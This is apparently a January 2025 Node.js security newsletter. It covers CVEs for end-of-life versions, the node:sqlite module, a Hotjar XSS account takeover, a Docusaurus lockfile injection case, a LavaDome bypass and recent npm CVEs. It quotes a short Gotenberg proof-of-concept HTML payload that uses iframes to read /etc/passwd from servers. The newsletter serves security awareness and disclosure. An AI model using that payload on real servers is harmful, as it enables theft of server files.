---
title: "Is Node.js Secure? Also SQLite in Node.js, Supply Chain Security with LavaDome, Docusaurus, Gotenberg XSS, and Hotjar Account Takeover"
author: "Liran Tal"
description: 
pubDate: 2025-01-13
slug: "is-nodejs-secure-sqlite-nodejs-supply-chain-security"
draft: false
image: ~/../public/images/newsletter/is-nodejs-secure.png
---

[Is Node.js Secure?](https://www.nodejs-security.com/blog/is-nodejs-secure) - Briefly exploring the Node.js threat model to draw some opinions on the security posture of the Node.js runtime. While not a definitive answer here, but a good starting point to understand the security model that the Node.js project follows.

![is node.js secure?](/images/newsletter/is-nodejs-secure.png)

## Headlines

[Node.js will start issuing CVEs for EOL versions](https://nodejs.org/en/blog/vulnerability/upcoming-cve-for-eol-versions) - In attempt to raise awareness and encourage users to upgrade to supported versions, the Node.js project will start issuing CVEs for end-of-life (EOL) versions.

[SQLite landed in Node.js 22.5.0](https://nodejs.org/api/sqlite.html) - SQLite in Node.js goes mainstream, just require the new `node:sqlite` module (no longer behind the previous command-line flag `--experimental-sqlite`). Shout out to [Colin Ihrig](https://github.com/cjihrig) for landing this pull request so you can now do this in native Node.js:

```js
'use strict';
const { DatabaseSync } = require('node:sqlite');
const database = new DatabaseSync(':memory:');

database.exec(`
  CREATE TABLE data(
    key INTEGER PRIMARY KEY,
    value TEXT
  ) STRICT
`);

const insert = database.prepare('INSERT INTO data (key, value) VALUES (?, ?)');
```

[Gotenberg local file read](https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMGOTENBERGGOTENBERGV8PKGGOTENBERG-7537081) - Gotenberg is a Docker-powered stateless API for PDF files, and was found vulnerable to local file read, making this proof-of-concept easily deployed to steal files from any server running it:

```html
<div class="page-break-after">
    <h2>/etc/passwd</h2>
    <iframe src="/etc/passwd"></iframe>

    <h2>\\localhost/etc/passwd</h2>
    <iframe src="\\localhost/etc/passwd"></iframe>
</div>
```

This exploit was [made public](https://github.com/DownUnderCTF/Challenges_2024_Public/blob/main/web/hah-got-em/solve/WRITEUP.md) as part of the DownUnder CTF (Capture The Flag) campaign 👏

---

[From Cross-site Scripting to Account TakeOver with the help of Hotjar](https://salt.security/blog/over-1-million-websites-are-at-risk-of-sensitive-information-leakage---xss-is-dead-long-live-xss) - A good write-up by the Salt Security team on how they found millions of websites using Hotjar vulnerable to XSS that can be elevated along with an OAuth flow to compromise accounts.

![hotjar cross-site scripting to account takeover from salt security](/images/newsletter/hotjar-xss-account-takeover.png)

---
​
What's happening in this lockfile diff?

![facebook docusaurus project lockfile injection story](/images/newsletter/facebook-docusaurus-lockfile-injection.png)

[Sebastien Lorber](https://x.com/sebastienlorber), maintainer of Docusaurus, caught that [pull request](https://github.com/facebook/docusaurus/pull/10266) making changes to dependencies and updating the lockfile too with a weird change. This case was an innocent mistaken that exposed a developer's internal company npm proxy, but Sebastien well understood the potential impact for lockfile injection and added [lockfile-lint](https://github.com/lirantal/lockfile-lint) as part of the project's CI security. The full story about [the mysterious supply chain concern of string-width-cjs npm package](https://snyk.io/blog/supply-chain-string-width-cjs-npm/).

[LavaDome bypass by detecting character height](https://github.com/LavaMoat/LavaDome/issues/48) - An interesting case that makes use of fonts and CSS rules to escape a sandbox and mutate the DOM. The specificity that requires the proof-of-concept to work shows how much the browser is complicated and hard to predict.

In related supply chain security news, Jamieson O'Reilly shared a few months ago [news that well-known IntelBroker account sells NPM access](https://www.linkedin.com/posts/theonejvo_pov-youre-one-of-17-million-developers-activity-7223191549424123904-ztGR?utm_source=share&utm_medium=member_desktop) on BreachForums, along with the company's GitHub repositories. Stay alert! 

![IntelBroker cyber criminal account selling NPM and GitHub access](/images/newsletter/intelbroker-npm-github-access.png)

---

## 📦 On npm

Stephan Meijer published [git-insight](https://www.npmjs.com/package/git-insight) to help you collect git and repository statistics across your entire user/organization on GitHub:

![npm package git insight](/images/newsletter/npm-package-git-insight.png)

## ❗ New Security Vulnerabilities

To catch up from closing 2024, here some of the latest CVE reports from December:

- **systeminformation** found vulnerable to CVE-2024-56334 [Arbitrary Code Injection](https://security.snyk.io/vuln/SNYK-JS-SYSTEMINFORMATION-8547981), 20 Dec 2024
- **jsii** found vulnerable to [Prototype Pollution](https://security.snyk.io/vuln/SNYK-JS-JSII-8543579), 18 Dec 2024
- **astro** found vulnerable to CVE-2024-56159 [Storage of File with Sensitive Data Under Web Root](https://security.snyk.io/vuln/SNYK-JS-ASTRO-8539778), 19 Dec 2024

## 💼 Hiring

- **Entro Security** is hiring for [Backend Engineer – NodeJS](https://entro.security/career/backend-engineer-nodejs/) in Tel Aviv 🇮🇱
- **Jit** is hiring for [FullStack Engineer](https://www.jit.io/jobs/sr-full-stack-engineer) in Tel Aviv 🇮🇱
